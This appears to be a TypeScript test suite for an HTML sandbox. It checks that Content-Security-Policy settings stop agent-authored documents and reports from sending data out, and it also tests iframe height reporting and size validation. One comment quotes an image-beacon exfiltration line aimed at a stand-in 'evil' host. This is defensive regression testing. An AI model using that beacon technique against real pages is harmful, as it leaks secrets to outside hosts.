import assert from "node:assert/strict";
import { test } from "node:test";
import { runInNewContext } from "node:vm";

import {
  PROJECT_ASSET_CSP,
  SANDBOXED_HTML_CSP,
  SANDBOXED_HTML_HEIGHT_MESSAGE,
  composeSandboxedHtmlDoc,
  htmlByteLength,
  validateSandboxedHtml,
} from "@/lib/html-sandbox";

// The profile-specific face of this module has its own suite
// (src/lib/agents/profile-html.test.ts); these cover the generic contract both
// surfaces rely on.

test("composed document carries the no-network CSP before any content", () => {
  const doc = composeSandboxedHtmlDoc("<h1>Hi</h1>");
  assert.ok(
    doc.includes(`<meta http-equiv="Content-Security-Policy" content="${SANDBOXED_HTML_CSP}">`),
  );
  assert.ok(doc.indexOf("Content-Security-Policy") < doc.indexOf("<h1>Hi</h1>"));
  assert.ok(SANDBOXED_HTML_CSP.includes("default-src 'none'"));
  assert.ok(SANDBOXED_HTML_CSP.includes("img-src data:"));
  // No network escape hatch may creep in: these directives would let an
  // agent-authored document phone out from the frame.
  assert.ok(!/connect-src|frame-src|font-src|https:/.test(SANDBOXED_HTML_CSP));
});

test("natural fit hides the document's own overflow, clamped fit does not", () => {
  assert.ok(
    composeSandboxedHtmlDoc("<p>x</p>", { overflow: "hidden" }).includes(
      "html,body{overflow:hidden}",
    ),
  );
  assert.ok(!composeSandboxedHtmlDoc("<p>x</p>").includes("overflow:hidden"));
});

// Exercise the actual injected reporter. These are independent layout metrics:
// the root scrollHeight is floored by the iframe viewport, but its layout box
// can be shorter once content reflows or an expanded section is collapsed.
function heightReporter() {
  const layout = {
    viewportHeight: 900,
    rootHeight: 416,
    bodyTop: 8,
    bodyHeight: 400,
    bodyScrollHeight: 400,
    scrollY: 0,
  };
  const heights: number[] = [];
  const listeners = new Map<string, () => void>();
  const observed: unknown[] = [];
  let resize = () => {};
  const document = {
    documentElement: {
      get scrollHeight() { return Math.max(layout.viewportHeight, layout.rootHeight); },
      getBoundingClientRect: () => ({ height: layout.rootHeight }),
    },
    body: {
      get scrollHeight() { return layout.bodyScrollHeight; },
      getBoundingClientRect: () => ({
        top: layout.bodyTop - layout.scrollY,
        height: layout.bodyHeight,
      }),
    },
  };
  const doc = composeSandboxedHtmlDoc("<p>Profile</p>");
  const script = doc.match(/<script>([\s\S]*?)<\/script>/)?.[1];
  assert.ok(script);
  runInNewContext(script, {
    document,
    window: { get scrollY() { return layout.scrollY; } },
    parent: {
      postMessage: (message: { type: string; height: number }, origin: string) => {
        assert.equal(message.type, SANDBOXED_HTML_HEIGHT_MESSAGE);
        assert.equal(origin, "*");
        heights.push(message.height);
      },
    },
    ResizeObserver: class {
      constructor(callback: () => void) { resize = callback; }
      observe(element: unknown) { observed.push(element); }
    },
    addEventListener: (type: string, callback: () => void) => listeners.set(type, callback),
  });
  assert.deepEqual(observed, [document.documentElement, document.body]);
  assert.ok(listeners.has("load"));
  listeners.get("load")!();
  return { layout, heights, resize: () => resize() };
}

test("frame height follows content instead of the existing iframe viewport", () => {
  const { layout, heights, resize } = heightReporter();
  assert.equal(heights.at(-1), 416);
  for (let i = 0; i < 5; i++) {
    layout.viewportHeight = heights.at(-1)! + 16;
    resize();
  }
  assert.deepEqual(heights, Array(6).fill(416), "spare frame space must not feed back into content height");

  // A wider viewport / collapsed section makes the same document shorter.
  layout.rootHeight = 216;
  layout.bodyHeight = layout.bodyScrollHeight = 200;
  resize();
  assert.equal(heights.at(-1), 216);
});

test("frame measurement retains margins and overflowing content", () => {
  const { layout, heights, resize } = heightReporter();
  assert.equal(heights.at(-1), 416, "the root box includes both body margins");
  layout.bodyScrollHeight = 700;
  resize();
  assert.equal(heights.at(-1), 708, "overflow beyond the body box must stay visible");
});

test("frame measurement is stable while scrolling and rounds fractional content up", () => {
  const { layout, heights, resize } = heightReporter();
  layout.scrollY = 150;
  resize();
  assert.equal(heights.at(-1), 416);
  layout.rootHeight = 416.25;
  layout.bodyHeight = 400.25;
  resize();
  assert.equal(heights.at(-1), 417);
});

test("dark class is stamped only for the dark theme", () => {
  assert.ok(composeSandboxedHtmlDoc("<p>x</p>", { dark: true }).includes('<html class="dark">'));
  assert.ok(!composeSandboxedHtmlDoc("<p>x</p>", { dark: false }).includes('class="dark"'));
});

test("the app's scheme is forced only when a surface asks for it", () => {
  assert.ok(!composeSandboxedHtmlDoc("<p>x</p>", { dark: true }).includes("data-agent-os-theme"));
  const doc = composeSandboxedHtmlDoc("<p>x</p>", { dark: false, scheme: "light" });
  const head = doc.slice(0, doc.indexOf("</head>"));
  assert.ok(head.includes("<script data-agent-os-theme>"));
  assert.ok(head.includes('"light"'));
});

test("byte length counts UTF-8, not characters", () => {
  assert.equal(htmlByteLength("abc"), 3);
  assert.equal(htmlByteLength("あ"), 3);
});

test("validation caps on bytes and names the offending field", () => {
  const options = { maxBytes: 16, field: "html", label: "16 B" };
  assert.deepEqual(validateSandboxedHtml("<p>ok</p>", options), {
    ok: true,
    html: "<p>ok</p>",
  });
  const rejected = validateSandboxedHtml("<p>あああああああ</p>", options);
  assert.equal(rejected.ok, false);
  if (rejected.ok) return;
  assert.match(rejected.error, /^html is too large/);
  assert.match(rejected.error, /16 B/);
});

test("null, undefined, and blank all mean 'no document'", () => {
  const options = { maxBytes: 1024, field: "html", label: "1 KB" };
  for (const value of [null, undefined, "", "  \n"]) {
    assert.deepEqual(validateSandboxedHtml(value, options), { ok: true, html: null });
  }
});

// ---- PROJECT_ASSET_CSP ----------------------------------------------------
// A Project report can be fed live Table data and can run read-only SQL over
// the page view's bridge, so this policy is what keeps it from having anywhere
// to send the result. These assertions are the regression guard: loosening any
// of them reopens an exfiltration channel.

/** The directive's source list, e.g. `img-src` → ["'self'", "data:", "blob:"]. */
function directive(name: string): string[] {
  const found = PROJECT_ASSET_CSP.split(";")
    .map((part) => part.trim())
    .find((part) => part === name || part.startsWith(`${name} `));
  assert.ok(found, `${name} must be present in PROJECT_ASSET_CSP`);
  return found.split(/\s+/).slice(1);
}

test("outbound connections are refused outright", () => {
  // fetch / XHR / WebSocket / sendBeacon — the silent, high-volume channel.
  assert.deepEqual(directive("connect-src"), ["'none'"]);
});

test("resource loads are pinned to this origin, closing URL-beacon exfiltration", () => {
  // `new Image().src = "https://evil/?" + secret` and its <script>/<link>
  // equivalents: allowing an external host here would leak via the URL alone.
  for (const name of ["default-src", "script-src", "style-src", "img-src", "media-src", "font-src"]) {
    const sources = directive(name);
    assert.ok(sources.includes("'self'"), `${name} should allow sibling files`);
    for (const source of sources) {
      assert.ok(
        ["'self'", "data:", "blob:", "'unsafe-inline'", "'unsafe-eval'"].includes(source),
        `${name} must not allow a remote source (${source})`,
      );
    }
  }
});

test("forms and nested frames cannot smuggle data out either", () => {
  assert.deepEqual(directive("form-action"), ["'none'"]);
  assert.deepEqual(directive("frame-src"), ["'none'"]);
  assert.deepEqual(directive("child-src"), ["'none'"]);
  // A rewritten <base> would repoint every relative URL at another origin.
  assert.deepEqual(directive("base-uri"), ["'none'"]);
});

test("sibling files and self-contained reports still work", () => {
  // The bundle's own files load by relative path, and reports inline their
  // scripts/styles; charting libraries reach for `new Function`.
  assert.ok(directive("script-src").includes("'unsafe-inline'"));
  assert.ok(directive("script-src").includes("'unsafe-eval'"));
  assert.ok(directive("style-src").includes("'unsafe-inline'"));
  assert.ok(directive("img-src").includes("data:"));
  // The sandbox tokens still lead, covering direct navigation to an asset.
  assert.ok(PROJECT_ASSET_CSP.startsWith("sandbox allow-scripts "));
});
